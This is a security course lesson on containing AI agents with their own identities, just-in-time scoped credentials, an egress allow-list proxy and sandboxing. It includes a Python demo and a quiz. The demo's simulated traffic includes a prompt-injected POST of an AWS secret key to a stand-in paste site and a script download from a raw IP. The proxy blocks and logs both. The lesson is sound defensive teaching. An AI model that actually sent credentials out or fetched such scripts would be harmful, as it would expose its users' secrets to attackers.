---
track: aisec
title: "Sandboxing and zero trust for agents"
short: Agent sandboxing
sub: Apply zero trust to agents: their own identities, just-in-time scoped credentials, and an egress proxy that allows a short list of destinations and logs everything, shown catching a credential exfiltration attempt.
---

:::goals
- apply verify-explicitly, least privilege and assume-breach to agents
- issue just-in-time, task-scoped credentials that expire
- contain an agent with an egress allow-list and full logging
- choose a sandbox for agent-run code
:::

## 1. Zero trust, extended to agents

Everything in [zero trust](#secops-17) applies, with extra weight because agents act fast and at scale:

- **Verify explicitly:** each agent and sub-agent has its **own identity**; when it acts for a person, it carries a **delegated** credential that names both. No credentials buried in prompts, code or images.
- **Least privilege, just in time:** grant access **for the task, when needed, for minutes**, then take it away. Not "it might need this later".
- **Assume breach:** expect that some agent will be misled; make sure it cannot do much, cannot talk to much, and is seen.
- Keep the **ingredients clean** (models, tools and data from trusted, scanned sources) and put **inspection** in front of and behind the agent: an AI gateway or firewall that checks prompts, tool calls and outputs.

## 2. A box with one door

```run
mkdir -p ~/lab/aisec && cd ~/lab/aisec
cat > egress.py <<'EOF'
# Run the agent in a box: every outbound request passes an egress proxy that allows a short list of
# destinations, logs everything, and every credential is just-in-time and short-lived.
import time
ALLOW = {"api.model-provider.example": {"POST"}, "pypi.org": {"GET"}, "github.com": {"GET"}}
log = []
def egress(method, host, path, body=""):
    ok = method in ALLOW.get(host, set())
    log.append((method, host, path, len(body), "allowed" if ok else "BLOCKED"))
    return ok

class JIT:
    def __init__(self): self.grants = {}
    def grant(self, task, scope, minutes, now): self.grants[task] = (scope, now + minutes * 60)
    def check(self, task, scope, now):
        s, exp = self.grants.get(task, (None, 0))
        return s == scope and now < exp
now = 1_800_000_000
jit = JIT(); jit.grant("fix-issue-42", "repo:write:shop-web", 15, now)

steps = [("POST", "api.model-provider.example", "/v1/messages", "prompt..."),
         ("GET", "pypi.org", "/simple/requests/", ""),
         ("GET", "github.com", "/acme/shop-web", ""),
         ("POST", "paste.evil.example", "/upload", "AWS_SECRET_ACCESS_KEY=... (from ~/.aws, read after an injected instruction)"),
         ("GET", "203.0.113.9", "/x.sh", "")]
for s in steps: egress(*s)
print(f"{'method':6} {'host':30} {'path':20} {'bytes':>5}  result")
for m, h, p, n, r in log: print(f"{m:6} {h:30} {p:20} {n:5}  {r}")
print("\npush to shop-web at minute 5: ", jit.check("fix-issue-42", "repo:write:shop-web", now + 300))
print("push to shop-web at minute 20:", jit.check("fix-issue-42", "repo:write:shop-web", now + 1200), "(grant expired)")
print("push to billing-svc:          ", jit.check("fix-issue-42", "repo:write:billing-svc", now + 300), "(never granted)")
print("alert:", [f"{h} {r}" for m, h, p, n, r in log if r == "BLOCKED"])
EOF
python3 egress.py
```

- The agent could reach its model provider, the package index and GitHub, and nothing else. The attempt to post `AWS_SECRET_ACCESS_KEY` to a paste site (the result of an injected instruction) was **blocked and logged**, and an alert fired. A download from a raw IP was blocked too.
- Its repository permission was **granted for one task, one repository, 15 minutes**. After that, or for another repository, it fails.

## 3. Where the agent's code runs

| Option | Isolation | Notes |
| --- | --- | --- |
| Your laptop, your user | none | full trifecta; avoid for autonomous agents |
| Container | process-level, shared kernel | drop capabilities, read-only root, no host mounts ([Linux under Kubernetes](#secops-18)) |
| gVisor / Kata / Firecracker microVM | strong | common for running untrusted code from models |
| Remote dev environment or cloud VM | strong | separate network, separate credentials, easy to throw away |

Combine the sandbox with the egress proxy, scoped credentials and logging. Throw the environment away after each task when you can.

## Common misconceptions

- "The agent runs in Docker, so it is sandboxed." Only if it has no secrets mounted, limited capabilities and restricted network.
- "Allow-lists break agents." Agents usually need a short, predictable list of destinations; start from the logs.
- "Logging every request creates alert fatigue." Log everything, alert on a few clear signals (blocked destinations, new hosts, secrets in outbound bodies).

## Practice (answers below)

1. Add `api.slack.com` with method POST to `ALLOW` only for a reporting agent. How would you express per-agent allow-lists?
2. An agent needs production database read access for one investigation. Describe the grant.
3. Which signal in the egress log would you alert on first?

:::recap
- Agents get **own identities**, **delegated** credentials and **just-in-time**, task-scoped grants.
- Contain them: **egress allow-list**, full logs, alerts on blocks.
- Run agent code in a **real sandbox** (microVM, remote environment), not on a credentialed laptop.
:::

:::note Answers
1. Key the allow-list by agent identity: `ALLOW[agent][host] = {methods}`, and pass the agent's identity with each request through the proxy. 2. A just-in-time, read-only grant to the specific database (or a replica), approved by a person, expiring in an hour, with queries logged. 3. Any BLOCKED request, especially POSTs with large bodies or bodies containing key-like strings.
:::

```quiz
? What is a just-in-time grant?
+ Access given for a specific task when needed and removed soon after
- Access given in advance in case it is needed
- A permanent admin role
- A shared password
! Least privilege in time.

? Why does an egress proxy help against prompt injection?
+ Even a misled agent cannot send data to unapproved destinations
- It removes injections from text
- It makes the model smarter
- It encrypts prompts
! It cuts the exfiltration leg.

? Which is the strongest isolation for running model-written code?
+ A microVM or separate VM
- A Python virtualenv
- Your laptop user account
- A different terminal window
! Separate kernel, separate credentials.
```
